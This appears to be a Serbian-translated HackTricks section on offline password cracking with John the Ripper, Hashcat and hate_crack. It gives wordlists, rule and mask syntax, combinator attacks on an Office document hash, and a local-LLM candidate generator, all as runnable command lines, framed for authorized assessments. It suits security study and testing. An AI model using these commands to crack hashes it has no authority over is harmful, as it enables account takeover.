**Primeri hash vrednosti:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### Hash-identifier

```bash
hash-identifier
> <HASH>
```

### Liste reči

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Passwords**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### **Alati za generisanje wordlista**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)**:** Napredni generator keyboard-walk obrazaca sa podesivim osnovnim znakovima, mapom tastature i putanjama.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### John mutation

Pročitajte _**/etc/john/john.conf**_ i podesite ga

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### Hashcat attacks

- **Wordlist attack** (`-a 0`) sa pravilima

**Hashcat** već dolazi sa **fasciklom koja sadrži pravila**, ali [**ovde možete pronaći druga zanimljiva pravila**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### Objasnite i analizirajte rule fajlove

Hashcat rules izvršavaju opcodes sleva nadesno. Ovo je lako pogrešno protumačiti kada operacije deluju na poziciji nula: `^e ^h ^t` prvo dodaje `e`, zatim `h`, pa `t` na početak, čime se `password` menja u `thepassword`. Zamene upoređuju bajtove i razlikuju velika i mala slova, pa pravilo kao što je `sa@` ne menja ništa kada je `A` veliko slovo. Testirajte nepoznata pravila na reprezentativnim osnovnim rečima sa malim, velikim i kombinovanim slovima pre nego što potrošite GPU vreme na njih.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) može da prikaže svakog kandidata tokom obrade i da sumira raspodelu opcodes u celom rule fajlu. Statički broj opcodes otkriva da li fajl uglavnom dodaje znakove na kraj ili početak, zamenjuje ih ili ih skraćuje. Oni ne dokazuju da će pravilo probiti lozinku, ali pomažu u izboru rule seta koji odgovara uočenim obrascima lozinki ciljne populacije.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### Smanjite broj suvišnih pravila pomoću debug logova

Hashcat debug režim beleži transformacije pravila odvojeno od uobičajenog izlaza o statusu i rezultatima. Režim `4` zapisuje `baseword:rule:candidate`; režim `5` dodaje izvornu listu reči. Uvek eksplicitno postavite `--debug-file`. U suprotnom, Hashcat otvara `hashcat.debugfile` u svom direktorijumu profila, a preusmeravanje stdout-a hvata izlaz konzole, a ne ove zapise. Debug datoteke se otvaraju u režimu dodavanja, zato uklonite ili rotirajte staru datoteku pre novog merenja i zaštitite je jer sadrži baseword-e i kandidate u otvorenom tekstu.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Koristite `frequency` da biste pronašli pravila koja se najčešće primenjuju, `basewords` da biste izmerili pokrivenost različitih ulaznih reči, a `candidates` da biste prebrojali različite izlaze. Rangiranje kandidata obično je najbolja polazna tačka za skraćivanje liste, jer često primenjeno pravilo i dalje može da pretvori mnogo ulaznih reči u iste kandidate. Kopirajte pravila najveće vrednosti u manju datoteku, ponovo je pokrenite nad preostalim hash vrednostima i uporedite izveštaje između pokretanja. Režim `5` takođe pokazuje da li svaka izvorna wordlist datoteka doprinosi korisnim osnovnim rečima; forsirajte parsiranje pomoću `--debug-mode 4` ili `--debug-mode 5` kada dvotačke u podacima otežavaju automatsko prepoznavanje.<sup>[[6]](#references)[[9]](#references)</sup>

- **Wordlist combinator** napad

Moguće je **kombinovati 2 wordlist datoteke u 1** pomoću hashcat-a.\
Ako je lista 1 sadržala reč **„hello“**, a druga 2 reda sa rečima **„world“** i **„earth“**, generisaće se reči `helloworld` i `helloearth`.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### Napadi kombinatorom vođeni gramatikom (primer šifrovanog Office dokumenta)

Lozinka može biti duga i sadržati više klasa znakova, a ipak imati mali **efektivni prostor pretrage** ako prati poznatu gramatiku. Za šifrovani Office dokument dobijen tokom ovlašćene procene, `office2john.py` izdvaja zapis za proveru lozinke; to omogućava lokalno pogađanje bez blokiranja, ograničavanja brzine ili MFA provera na mreži. Time se ne zaobilazi šifrovanje dokumenta.<sup>[[2]](#references)[[5]](#references)</sup>

Uklonite polje sa nazivom datoteke koje John dodaje ispred, tako da Hashcat dobije samo verifikator:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Izaberite `-m` na osnovu izdvojenog prefiksa, a ne ekstenzije datoteke. Hashcat mapira `$office$*2007*`, `$office$*2010*` i `$office$*2013*` u režime `9400`, `9500` i `9600`; zastareli zapisi `$oldoffice$0/$1` i `$oldoffice$3/$4` koriste režime `9700` i `9800`.<sup>[[3]](#references)</sup>

Ako informacije o ponovnoj upotrebi lozinki, pravilima, nagoveštajima ili osobama koje poznaju korisnika otkriju gramatiku kao što je `<word><number><optional !><word>`, pripremite nezavisno nabrojivi prefiks kao levi rečnik. Ovaj primer testira brojeve od `0` do `99`; opseg i transformacije prilagodite dokazima prikupljenim tokom procene.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat attack mode `1` dodaje svaki red desnog rečnika na kraj svakog reda levog rečnika, tako da datoteke sa `L` i `R` redova daju `L × R` kandidata pre primene bilo kakvih pravila. Sledeća komanda je namenjena posebno za legacy `$oldoffice$3/$4` zapis; promenite mode za druge Office formate.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Ovaj obrazac pretprocesiranja može se primeniti i na druge formate koji se mogu proveriti offline: generišite samo verovatne varijante velikih i malih slova, datuma, separatora, cifara ili interpunkcije za jednu komponentu, pa je zatim kombinujte sa preostalom komponentom umesto da brute-force-ujete nominalnu punu dužinu.<sup>[[4]](#references)[[5]](#references)</sup>

- **Mask attack** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### Proverite `.hcmask` datoteke pre pokretanja

Neispravan red može da se provuče među ispravnim maskama, zato pre pokretanja napada proverite celu datoteku i procenjeni prostor ključeva. HashcatRosetta prijavljuje red koji sadrži grešku i vraća status različit od nule ako je bilo koja maska neispravna, pa je ova provera pogodna za skripte ili CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Nemojte normalizovati mask fajlove pomoću generičkih CSV ili tekstualnih parsera. Hashcat podržava prilagođene skupove znakova `?1` do `?8`, tretira `#` kao komentar samo kada je prvi bajt i uklanja escape sekvence sa obrnutom kosom crtom u jednom prolazu, pre tumačenja tokena `?`. Zato se razmaci pre `#` tretiraju kao podaci maske, a escaping može promeniti da li je niz literal ili token skupa znakova.<sup>[[6]](#references)[[9]](#references)</sup>

- Napad Wordlist + Mask (`-a 6`) / Mask + Wordlist (`-a 7`)

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### Hashcat napadi prilagođeni cilju uz hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) orkestrira lokalne Hashcat sesije nakon što imate datoteku sa hash-evima i znate Hashcat režim. Hashcat mora biti zasebno instaliran. Klonirajte repozitorijum sa podmodulima, pokrenite `make`, a zatim započnite interaktivnu sesiju; primer režima `1000` odnosi se na NTLM, a ne na univerzalnu podrazumevanu vrednost. U postojećim klonovima pre korišćenja opcija PCFG i PRINCE-LING pokrenite `git submodule update --init --recursive`.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Naučite gramatiku iz oporavljenih otvorenih tekstova.** Pokrenite početni prolaz kroz rečnik i pravila, a zatim obučite `pcfg_cracker` pomoću otvorenih tekstova relevantnih za cilj. Podesite `pcfgRuleset` u `config.json` na obučeni skup pravila i izaberite PCFG (meni `20`) da biste verovatne strukture prosleđivali u Hashcat ili PRINCE-LING (`21`) da biste napravili PRINCE početnu listu vođenu gramatikom. Ograničite broj kandidata koje generišu ova dva alata pomoću `pcfgMaxCandidates` i `pcfgPrinceLingMaxCandidates`; hate_crack ne obučava gramatiku umesto vas. PCFG uči verovatnoću struktura kao što su osnovna reč praćena ciframa i simbolima, za razliku od fiksne gramatike u [primeru napada kombinatorom](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Izvedi pravila unazad na osnovu poznatih lozinki.** Spoonman (meni `22`) uzima korpus u čistom tekstu, uključujući nepraznu `.out` datoteku trenutne sesije, i izvodi mala slova kao basewords, zajedno sa Hashcat pravilima koja rekonstruišu uočene lozinke. Rangira pravila prema broju lozinki iz korpusa koje reprodukuju. Počni od nivoa koji pokriva 50% lozinki i proširi ga samo ako je opravdano povećanje keyspace-a; kombinuj izvedene basewords sa drugim relevantnim listama reči kada pokrivenost ograničava nedostajuće stablo reči, a ne mutacija. Hashcat prihvata najviše 31 funkciju po pravilu, a njegova abeceda pozicija obuhvata samo indekse `0`–`35`; Spoonman koristi doslovni baseword i no-op pravilo kada lozinka ne može da se kodira. Veoma veliki korpusi mogu dostići ograničenje brojača zbog ograničene memorije, zato proveri prijavljenu pokrivenost umesto da pretpostaviš potpunu rekonstrukciju. Pre samostalnog ponovnog korišćenja izlaza pogledaj [ponašanje Hashcat pravila](#explain-and-profile-rule-files).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Izaberi generator prema dostupnim dokazima.** OMEN (`13`) obučava model prelaza između znakova na osnovu liste lozinki i generiše kandidate po redosledu verovatnoće, uz ograničenje `omenMaxCandidates`. Markov brute force (`15`) može umesto toga da napravi `.hcstat2` tabelu iz trenutnih provaljenih lozinki u `.out` datoteci ili iz izabrane liste i da testira inkrementalni raspon dužina. Kada su informacije o meti u obliku proze, a ne lozinki, N-gram (`16`) prosleđuje korpus, uključujući gzip ulaz, programu `ngramX.bin`; podrazumevana veličina grupe je tri. Ovo su alternative, a ne tri kopije iste liste kandidata.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Proširuj samo male, verovatne skupove.** Permutation (`17`) menja redosled svih znakova u svakoj ulaznoj reči, pa i jedna reč od osam znakova daje `8!` permutacija. Combipow (`19`) generiše neprazne kombinacije podskupova iz kratkog skupa reči za passphrase; `-s` umeće razmake, a alat odbija više od 63 ulazna reda. Combinator (`6`) može da spaja više lista reči pomoću separatora preko `--sepFill`; obično spajanje dveju lista pokriveno je gore opisanim [nativnim Hashcat combinator-om](#hashcat-attacks).<sup>[[13]](#references)[[14]](#references)</sup>

**Odredi budžet za napade sa povratnom spregom.** Fingerprint (`5`) iterativno proširuje novootkrivene lozinke, koristeći sve veću dužinu fragmenata, umesto da u svakoj rundi ponovo obrađuje ceo korpus; prag keyspace-a za kombinacije preskače preveliki prolaz `-a 1`. Hybrid (`7`) prvo isprobava jeftinije dodatke `?s?d`, pa zatim šire maske za dodavanje prefiksa ili sufiksa `?a`; trajanje izvršavanja ograničava `hcatHybridMaxRuntime`. Ovo je važno zato što je cena hibridnog prolaza jednaka veličini liste reči pomnoženoj prostorom maske, pa široka maska nad velikom listom može daleko premašiti početne prolaze.<sup>[[13]](#references)[[14]](#references)</sup>

**Generiši kandidate iz oporavljenih lozinki pomoću lokalnog LLM-a.** Nakon početnog prolaza koji je napravio nepraznu datoteku `<hashfile>.out`, hate_crack-ov LLM napad (glavni meni `12`, podmeni **Cracked passwords** `3`) može da zaključi koje su basewords, godine, sufiksi i velika i mala slova karakteristični za metu, pa zatim da prosledi nove kandidate Hashcat-u. Manji korpusi mogu da uključe oporavljene čitljive lozinke u upit modelu; veći korpusi se umesto toga sažimaju u statistiku. Ovaj pristup uopštava uočene obrasce, umesto da samo ponavlja fiksna [pravila](#explain-and-profile-rule-files) ili [maske](#hashcat-attacks) navedene iznad.<sup>[[13]](#references)[[14]](#references)</sup>

Podesi već pokrenuti lokalni Ollama model u hate_crack-ovoj `.env` datoteci; model se ne preuzima automatski. `OLLAMA_NO_CLOUD=true` odbija modele označene kao cloud i adrese eksternih endpoint-a. Sam endpoint na localhost-u nije dovoljan: Ollama može udaljeno da posreduje za `-cloud` model, a upiti mogu da sadrže oporavljene čitljive lozinke ili statistiku korpusa. Ovo podešavanje i dalje dozvoljava endpoint-e na privatnoj mreži i ne može da isključi posrednički proxy za prenos, zato proveri putanju zaključivanja pre slanja podataka klijenta.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Uporedite prinos kandidata sa jeftinijim prolazima pomoću pravila, maski i modela obučenog na ciljnom skupu pre nego što izdvojite veći budžet. Model generiše pogađanja; Hashcat ih i dalje proverava u odnosu na hash vrednosti.<sup>[[13]](#references)[[14]](#references)</sup>

#### Hashcat režimi

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Cracking Linux Hashes - /etc/shadow fajl

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Crackovanje Windows hash-eva

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Razbijanje uobičajenih hash-eva aplikacija

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Литература

- [1] [Unutar GoBruteforcer-a: podrazumevane postavke servera generisane pomoću AI, slabe lozinke i kampanje usmerene na kriptovalute](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper: `office2john.py`](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Primeri hash vrednosti za Hashcat i režimi za Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [combinator attack u Hashcat-u](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Planiranje nasleđivanja akreditiva](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Repozitorijum HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Implementacija debug fajla u Hashcat-u](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Pomoć za komandnu liniju Hashcat-a](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Čitanje kamena iz Rozete za razbijanje lozinki](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Repozitorijum i upotreba PCFG Cracker-a](https://github.com/lakiw/pcfg_cracker)
- [11] [Repozitorijum i korisničko uputstvo za OMEN](https://github.com/RUB-SysSec/OMEN)
- [12] [Originalni issue i dizajn izvođenja pravila za Spoonman](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Repozitorijum hate_crack i dokumentacija napada](https://github.com/trustedsec/hate_crack)
- [14] [Šta je novo u hate_crack od verzije 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Politika odredišta LLM-a u hate_crack-u](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Upotreba bkcrack-a](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack: uputstvo za known-plaintext](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
{{#include ../banners/hacktricks-training.md}}
